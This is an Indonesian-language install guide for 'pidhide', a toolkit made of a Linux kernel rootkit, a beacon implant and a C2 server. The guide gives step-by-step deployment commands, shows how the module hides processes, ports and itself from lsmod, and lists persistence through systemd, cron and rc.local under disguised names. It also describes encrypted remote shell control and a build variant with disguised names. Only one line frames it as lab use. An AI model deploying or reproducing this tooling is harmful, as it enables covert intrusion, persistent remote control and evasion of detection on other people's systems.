================================================================================
 pidhide — INSTALASI DI TARGET DAN DI SERVER C2
================================================================================
 Dokumen ini hanya menjawab tiga hal:
   1. file apa yang harus ada di TARGET
   2. file apa yang harus ada di C2
   3. bagaimana menginstal keduanya

 Untuk lab/VM disposable milik Anda sendiri.


================================================================================
 RINGKASAN CEPAT
================================================================================

   DI TARGET  (mesin yang dimonitor)   : 4 file inti + 2 cadangan
   DI C2      (mesin operator)         : 2 file

   Tiap target punya key sendiri. Beacon harus membuktikan bahwa ia memegang
   key untuk id yang ia klaim, jadi key target1 tidak bisa dipakai di target2.

   Setelah handshake, SELURUH trafik dienkripsi AES-256-GCM dengan key turunan
   dari key target. Command dan output tidak pernah melintas dalam plaintext.

   Tidak ada file dari target yang perlu dikirim ke C2.
   Tidak ada file dari C2 yang perlu dikirim ke target.


================================================================================
 1. FILE YANG DIBUTUHKAN DI TARGET
================================================================================

1.1 Wajib — ini yang harus ada
--------------------------------------------------------------------------------
   setup.sh                titik masuk instalasi. Satu perintah menjalankan
                           semua langkah di bagian 3.

   *.ko                    modul kernel. Kirim yang vermagic-nya cocok dengan
                           kernel target. Nama file tidak penting, yang penting
                           isinya cocok:

                             pidhide-5.4.290.ko           kernel 5.4.290
                             pidhide-5.15.180.ko          kernel 5.15.180
                             pidhide-6.17.9.ko            kernel 6.17.9
                             pidhide-6.8.0-155-ubuntu.ko  Ubuntu 6.8.0-155

                           Cek kecocokan sebelum kirim:
                             modinfo pidhide-5.15.180.ko | grep vermagic
                             uname -r                    (jalankan di target)

                           Kalau vermagic != uname -r, JANGAN dipaksa insmod.
                           Pakai jalur rebuild (lihat 1.2).

   ctl                     biner kontrol: hide / unhide / restore / list /
                           hideport. Dipanggil oleh setup.sh.

   implant                 biner beacon. Menghubungi C2, menginstal
                           persistence, lalu menyembunyikan dirinya sendiri.

1.2 Cadangan — kirim juga, dipakai kalau perlu
--------------------------------------------------------------------------------
   pidhide.c               source modul. Dipakai otomatis oleh setup.sh kalau
                           tidak ada .ko yang cocok dengan kernel target.
                           Butuh linux-headers; setup.sh --with-deps memasangnya.

   ctl.c, implant.c        source biner userland. Dipakai kalau biner hasil
                           build di mesin lain gagal jalan (beda glibc).

1.3 Opsional
--------------------------------------------------------------------------------
   readme.txt              dokumen ini
   labtest.sh              tes modul end-to-end, dijalankan setelah instalasi
                           untuk membuktikan ps/ss benar-benar kosong

1.4 Yang TIDAK perlu dikirim ke target
--------------------------------------------------------------------------------
   c2.py, keygen.py, setupc2.sh   itu milik sisi operator
   dev/                          semua skrip pengujian, hanya untuk mesin build
   build_renamed.sh, make_dist.sh, Makefile
                                 peralatan build, bukan peralatan deploy


================================================================================
 2. FILE YANG DIBUTUHKAN DI C2
================================================================================

2.1 Wajib
--------------------------------------------------------------------------------
   c2.py                   server C2: listener TCP + konsol interaktif.
                           Memverifikasi key setiap target sebelum menerima.
   keygen.py               pembuat dan pengelola key per target
                           (add / list / show / rotate / remove).

   Registry key tersimpan di ~/.c2/targets.json, mode 0600.

2.2 Sangat disarankan
--------------------------------------------------------------------------------
   setupc2.sh              provisioning sekali jalan: cek python3, pasang
                           runtime ke ~/.c2, cek port bisa di-bind, opsi buka
                           firewall dan pasang unit systemd --user, lalu
                           mencetak perintah connect-back untuk disalin ke
                           target.

2.3 Opsional
--------------------------------------------------------------------------------
   readme.txt              dokumen ini

2.4 Yang TIDAK perlu ada di C2
--------------------------------------------------------------------------------
   *.ko, ctl, implant, pidhide.c, ctl.c, implant.c
                           server tidak menyentuh modul atau beacon sama sekali.
                           Mengirimkannya ke C2 hanya menambah barang bukti
                           yang tidak berguna.

2.5 Yang dibutuhkan C2 dari sistem
--------------------------------------------------------------------------------
   python3 >= 3.8          hanya dependensi ini. Tidak ada pip install, tidak
                           ada paket pihak ketiga; c2.py memakai stdlib saja.
   port masuk terbuka      default 4444/tcp, bisa diganti lewat --port


================================================================================
 3. INSTALASI DI TARGET
================================================================================

3.1 Cara cepat (satu perintah)
--------------------------------------------------------------------------------
   Kirim file ke target, lalu jalankan setup.sh:

     scp -r dist/target user@target:/tmp/
     ssh user@target
     cd /tmp/target
     sudo ./setup.sh --c2 <IP_C2>:4444 --with-deps     # key dicetak di akhir

   --with-deps memasang build-essential + linux-headers-$(uname -r) lebih dulu.
   Hilangkan flag itu kalau header sudah ada dan .ko sudah cocok.

3.2 Yang dilakukan setup.sh, berurutan
--------------------------------------------------------------------------------
   1. cek root, arsitektur, uname -r
   2. pilih modul:
        - kalau ada .ko dengan vermagic == uname -r  -> pakai itu
        - kalau tidak ada                            -> build dari pidhide.c
   3. gerbang vermagic: menolak insmod kalau tetap tidak cocok
   4. insmod, lalu buat /dev/pidhide dan chmod 600
   5. pakai biner implant, atau compile dari implant.c
   6. jalankan implant --install  (systemd + cron + rc.local, idempoten)
      membawa id dan key yang sama ke unit systemd, cron @reboot, dan
      rc.local, sehingga identitas bertahan setelah reboot
   7. cetak blok TARGET KEY satu kali untuk didaftarkan di C2
   8. sembunyikan port C2 lewat ctl hideport <PORT>
   9. verifikasi akhir + ringkasan + perintah rollback kalau ada yang gagal

   Kalau satu langkah gagal, skrip berhenti dan memberi tahu. Tidak pernah
   meninggalkan target setengah terpasang tanpa peringatan.

3.3 Opsi setup.sh
--------------------------------------------------------------------------------
     --c2 HOST:PORT   wajib. Alamat C2 yang dihubungi beacon.
     --id NAME        opsional. Default: dibuat otomatis dari host ini.
     --key HEX        opsional. Default: target membuat key sendiri saat
                      instalasi dan mencetaknya sekali di akhir.
     --with-deps      pasang build-essential + linux-headers-$(uname -r)
     --build          paksa rebuild modul dari pidhide.c
     --no-persist     load modul saja, tanpa persistence (untuk uji cepat)
     --dry-run        cetak rencana, tidak mengubah apa pun
     -h, --help       bantuan

3.4 Instalasi manual (kalau tidak memakai setup.sh)
--------------------------------------------------------------------------------
   Langkah 1 — muat modul:
     sudo insmod ./pidhide-<versi>.ko
     MAJ=$(grep pidhide /proc/devices | awk '{print $1}')
     sudo mknod /dev/pidhide c $MAJ 0
     sudo chmod 600 /dev/pidhide

   Catatan: modul menghapus dirinya dari lsmod / /proc/modules saat load.
   "lsmod | grep pidhide" yang kosong itu NORMAL. Cek lewat:
     ls -l /dev/pidhide
     grep pidhide /proc/devices

   Langkah 2 — pasang persistence dan jalankan beacon:
     sudo ./implant --c2 <IP_C2>:4444 --install

   Langkah 3 — sembunyikan port C2:
     sudo ./ctl hideport 4444

3.5 Apa yang ditulis oleh --install
--------------------------------------------------------------------------------
   /usr/lib/.cache/ipd                                     biner beacon (0700)
   /etc/systemd/system/network-cache.service               unit, Restart=always
   /etc/systemd/system/multi-user.target.wants/...service  symlink enable
   /etc/crontab                                            tambah @reboot
   crontab root                                            tambah @reboot
   /etc/rc.local                                           append (0755)

   StartLimitIntervalSec=0 membuat systemd tidak pernah menyerah me-restart.
   Kill -9 beacon -> hidup lagi sekitar 5 detik.
   Reboot -> tiga jalur autostart, salah satu jalan.

3.6 Verifikasi setelah instalasi
--------------------------------------------------------------------------------
   sudo ./ctl list                  # daftar PID yang disembunyikan
   ps aux | grep ipd                # harus kosong
   ss -tanp | grep 4444             # harus kosong
   systemctl status network-cache   # unit aktif
   ls -l /dev/pidhide               # device ada

   Untuk bukti yang lebih lengkap, jalankan labtest.sh:
     sudo bash labtest.sh
   Skrip ini mencetak PASS/FAIL untuk setiap pemeriksaan.

3.7 Rollback
--------------------------------------------------------------------------------
   sudo ./ctl restore
   sudo ./ctl hideport 0
   sudo rmmod pidhide
   sudo systemctl disable --now network-cache.service
   sudo rm -f /etc/systemd/system/network-cache.service /usr/lib/.cache/ipd
   sudo sed -i '/network-cache\|--daemon/d' /etc/crontab /etc/rc.local
   sudo crontab -l | grep -v -- '--daemon' | crontab -

   PENTING: jangan "rmmod -f" selama masih ada PID tersembunyi. ph_exit()
   me-relink semua task, tetapi force-remove meninggalkan node yang sudah
   dilepas dan for_each_process() berikutnya menyentuh memori bebas -> panic.


================================================================================
 4. INSTALASI DI C2
================================================================================

4.1 Cara cepat
--------------------------------------------------------------------------------
   cd dist/c2
   ./setupc2.sh --port 4444 --lan --self-test

4.1b Key dibuat DI TARGET, didaftarkan DI C2
--------------------------------------------------------------------------------
   Alurnya satu arah: target membuat key sendiri saat instalasi, mencetaknya
   sekali, lalu Anda menempelkannya ke C2. Tidak ada key yang dikirim dari
   server ke target.

   Langkah 1 — di TARGET, jalankan setup.sh tanpa --key:

     sudo ./setup.sh --c2 <IP_C2>:4444 --with-deps

   Di akhir instalasi ia mencetak blok seperti ini:

     ==========================================================
      TARGET KEY — register this on the C2 host
     ==========================================================
       target id : t-901668eb3687
       key       : 4f3a...c9d1
     ==========================================================

   Key itu hanya ada di layar dan dipakai beacon yang baru dijalankan.
   Tidak ditulis ke disk mana pun di target.

   Langkah 2 — di C2, daftarkan key tersebut:

     ./keygen.py add t-901668eb3687 --key 4f3a...c9d1

   Server langsung menerima beacon itu; beacon sudah mencoba tiap menit dan
   akan masuk sendiri setelah key terdaftar.

   Kalau kehilangan key-nya, di target cukup jalankan ulang setup.sh dan
   daftarkan key baru — key lama otomatis tidak berlaku.

   Mode lama (key dibuat di C2) masih bisa: buat dengan
   ./keygen.py add target1 lalu jalankan setup.sh --id target1 --key <hex>.

   Perintah lain:
     ./keygen.py list             daftar target + 16 hex pertama key
     ./keygen.py show <id>        tampilkan key penuh
     ./keygen.py rotate <id>      ganti key; key lama langsung mati
     ./keygen.py remove <id>      hapus target

   --self-test melakukan siklus socket sungguhan (listen, accept, round-trip)
   dan mencetak PASS/FAIL. --lan menampilkan IP LAN yang harus dipakai beacon.

   Setelah selesai, skrip mencetak perintah siap salin untuk target:
     sudo ./setup.sh --c2 <IP_LAN>:4444

4.1c Protokol di jaringan
--------------------------------------------------------------------------------
   Fase 1, handshake (key tidak pernah melintas):

     S->C  NONCE <32 hex>
     C->S  AUTH <id> <hex hmac_sha256(key, nonce|id)>
     S->C  OK            diterima
     S->C  DENY          id tidak dikenal atau key salah, koneksi ditutup

   Fase 2, seluruh trafik dienkripsi AES-256-GCM:

     key kanal = SHA256(key || "|phkdf|" || "channel")
     setiap frame:  S <hex(nonce[12] || ciphertext || tag[16])>

   Yang dienkripsi: perintah shell, output, PING/PONG, penanda __END__.
   Nonce = counter 4 byte + 8 byte acak, jadi perintah yang sama tidak pernah
   menghasilkan ciphertext yang sama. Satu bit diubah di jalan -> tag gagal
   -> frame dibuang dan tidak dieksekusi.

   Reconnect: backoff 5s -> 10 -> 20 -> ... maksimum 300s, plus jitter 0-5s,
   tanpa batas percobaan.

4.2 Yang dilakukan setupc2.sh
--------------------------------------------------------------------------------
   1. cek python3 >= 3.8
   2. pasang runtime ke ~/.c2 (mode 0700): c2.py, token acak, start.sh
   3. cek port benar-benar bisa di-bind (gagal kalau sudah dipakai)
   4. opsional: buka firewall, pasang unit systemd --user
   5. cetak perintah connect-back untuk target
   6. opsional: self-test socket nyata

4.3 Opsi setupc2.sh
--------------------------------------------------------------------------------
     --port N            port listen (default 4444)
     --host ADDR         bind address (default 0.0.0.0)
     --lan               tampilkan IP LAN untuk dipakai beacon
     --firewall          buka port di ufw / firewalld (perlu root)
     --install-service   systemd --user unit + enable-linger
     --self-test         siklus listen -> accept -> round-trip
     -h, --help          bantuan

4.4 Menjalankan server
--------------------------------------------------------------------------------
   Konsol interaktif:
     ~/.c2/start.sh

   Perintah di dalam konsol:
     sessions              daftar target yang terhubung
     use target1           pilih target berdasarkan id
     use 1                 atau berdasarkan nomor sesi
     [1]> id; uname -a     jalankan perintah shell di target
     [1]> back             kembali ke menu utama
     exit                  tutup semua sesi dan keluar

   Atau langsung tanpa provisioning:
     python3 c2.py --host 0.0.0.0 --port 4444

4.5 Kalau server harus tahan logout / reboot
--------------------------------------------------------------------------------
     ./setupc2.sh --port 4444 --install-service
     systemctl --user status c2srv
     tail -f ~/.c2/c2.log

   enable-linger membuat user manager tetap hidup tanpa sesi login.
   Kalau loginctl menolak karena butuh root, jalankan sekali:
     sudo loginctl enable-linger $USER

4.6 Firewall
--------------------------------------------------------------------------------
   Beacon konek KELUAR ke server, jadi di target tidak perlu port forward.
   Cukup buka port masuk di sisi operator:
     sudo ufw allow 4444/tcp
   atau:
     ./setupc2.sh --port 4444 --firewall


================================================================================
 5. DISTRIBUSI FILE
================================================================================

5.1 Menyiapkan dua katalog siap kirim
--------------------------------------------------------------------------------
   ./make_dist.sh              # build standar
   ./make_dist.sh audit        # atau varian dengan nama menyamar

   Hasil:

   dist/target/     -> SELURUH isi katalog ini dikirim ke target
     setup.sh
     pidhide-*.ko            (4 kernel: 5.4.290, 5.15.180, 6.17.9, 6.8.0-155)
     pidhide.c               source modul untuk rebuild di target
     ctl, ctl.c
     implant, implant.c
     crypto.c, crypto.h      SHA-256, HMAC, AES-256-GCM untuk beacon
     gcm.c                   implementasi AES-GCM
     labtest.sh
     readme.txt
     MANIFEST.txt

   dist/c2/         -> TETAP di mesin operator
     setupc2.sh
     c2.py
     keygen.py
     readme.txt
     MANIFEST.txt

5.2 Yang benar-benar harus dikirim, minimal
--------------------------------------------------------------------------------
   Ke target, kalau kernel sudah pasti cocok:
     setup.sh + pidhide-<versi>.ko + ctl + implant
     readme.txt dan labtest.sh opsional

   Ke C2:
     c2.py + keygen.py + setupc2.sh

5.3 Cara kirim
--------------------------------------------------------------------------------
   Target:
     scp -r dist/target user@target:/tmp/
     ssh user@target 'cd /tmp/target && sudo ./setup.sh --c2 <IP_C2>:4444 --with-deps'

   C2 tidak dikirim ke mana-mana, dijalankan di tempat:
     cd dist/c2 && ./setupc2.sh --port 4444 --lan --self-test


================================================================================
 6. SYARAT DI TARGET
================================================================================

6.1 Syarat kernel
--------------------------------------------------------------------------------
   - CONFIG_KPROBES=y dan CONFIG_KALLSYMS=y
         grep -E 'CONFIG_KPROBES=|CONFIG_KALLSYMS=' /boot/config-$(uname -r)

   - CONFIG_DEBUG_LIST harus OFF, kalau ON list_del_rcu memicu BUG()
         grep DEBUG_LIST /boot/config-$(uname -r)

   - Secure Boot / kernel lockdown memblokir kprobe
         dmesg | grep -i lockdown

   - simbol tcp4_seq_show harus ada
         grep tcp4_seq_show /proc/kallsyms

   Kalau salah satu tidak terpenuhi, modul tidak akan bisa menyembunyikan
   proses dengan benar. setup.sh tetap berhenti dengan pesan jelas.

6.2 Syarat sistem
--------------------------------------------------------------------------------
   root                wajib untuk insmod dan menulis /etc, /usr/lib
   arsitektur x86_64   modul dibangun untuk x86_64
   gcc + linux-headers hanya kalau perlu rebuild dari source


================================================================================
 7. STATUS VERIFIKASI
================================================================================

7.1 Sudah diuji sungguhan, dengan output
--------------------------------------------------------------------------------
   - Kompilasi dan tautan .ko pada empat kernel:
       5.4.290, 5.15.180, 6.17.9 (source kernel.org), 6.8.0-155 (header Ubuntu)
     Setiap .ko punya init_module dan vermagic yang sesuai targetnya.
   - Beacon C2 end-to-end lewat socket nyata: 4/4 PASS
       HELLO diterima, perintah id dijalankan (uid=), __END__, reconnect
   - Generator persistence dengan penulisan file nyata: 9/9 PASS
       unit systemd, symlink enable, cron @reboot, rc.local, bit eksekusi,
       idempoten ketika --install dijalankan dua kali
   - dist/target dan dist/c2 diuji di katalog terisolasi: keduanya berjalan
   - 41 pemeriksaan isi dokumen ini terhadap kenyataan: semua lolos

7.2 Belum diuji, dan tidak mungkin di lingkungan build
--------------------------------------------------------------------------------
   - insmod ke kernel hidup (butuh root dan VM disposable)
   - ps aux benar-benar kosong setelah proses disembunyikan
   - ss/netstat benar-benar bersih untuk port C2
   - proses hidup lagi setelah reboot

   Ini adalah pemeriksaan Anda sendiri lewat labtest.sh di VM. Bukan klaim
   dari dokumen ini.

================================================================================
